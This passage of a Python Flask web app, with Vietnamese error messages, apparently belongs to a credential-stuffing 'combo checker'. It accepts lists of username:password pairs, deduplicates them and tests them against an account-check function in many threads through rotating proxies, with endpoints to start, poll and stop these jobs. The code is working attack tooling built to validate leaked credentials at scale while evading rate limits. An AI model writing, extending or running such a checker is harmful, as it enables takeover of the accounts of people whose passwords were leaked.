        return jsonify({"ok": False, "error": "Thiếu tài khoản hoặc mật khẩu"}), 400
    res = check_account_web(user, password, timeout=timeout, fetch_info=True, proxy=proxy)
    return jsonify({"ok": True, "result": res})


@app.post("/api/job/start")
def api_job_start():
    data = request.get_json(silent=True) or {}
    raw_combos = data.get("combos") or []
    threads = int(data.get("threads") or 10)
    timeout = int(data.get("timeout") or 10)
    proxies = [p for p in (parse_proxy_line(x) for x in (data.get("proxies") or [])) if p]

    combos = []
    seen = set()
    for line in raw_combos:
        s = str(line).strip()
        if not s:
            continue
        sep = "|" if "|" in s else ":"
        if sep in s:
            a, p = s.split(sep, 1)
            a, p = a.strip(), p.strip()
            if a and p and f"{a}:{p}" not in seen:
                seen.add(f"{a}:{p}")
                combos.append((a, p))

    if not combos:
        return jsonify({"ok": False, "error": "Danh sách combo rỗng hoặc sai định dạng user:pass"}), 400

    job = CheckJob(combos=combos, threads=threads, timeout=timeout, proxies=proxies)
    with _JOBS_LOCK:
        _JOBS[job.id] = job
    threading.Thread(target=_run_job, args=(job,), daemon=True).start()
    return jsonify({"ok": True, "job_id": job.id})


@app.get("/api/job/<job_id>")
def api_job_status(job_id):
    with _JOBS_LOCK:
        job = _JOBS.get(job_id)
    if not job:
        return jsonify({"ok": False, "error": "Không tìm thấy job"}), 404
    snap = job.snapshot()
    snap["ok"] = True
    return jsonify(snap)


@app.post("/api/job/<job_id>/stop")
def api_job_stop(job_id):
    with _JOBS_LOCK:
        job = _JOBS.get(job_id)
    if not job:
        return jsonify({"ok": False, "error": "Không tìm thấy job"}), 404
    job.stop_requested = True
    return jsonify({"ok": True})


if __name__ == "__main__":
    host = os.environ.get("HOST", "0.0.0.0")
    port = int(os.environ.get("PORT", 5000))
    app.run(host=host, port=port, threaded=True)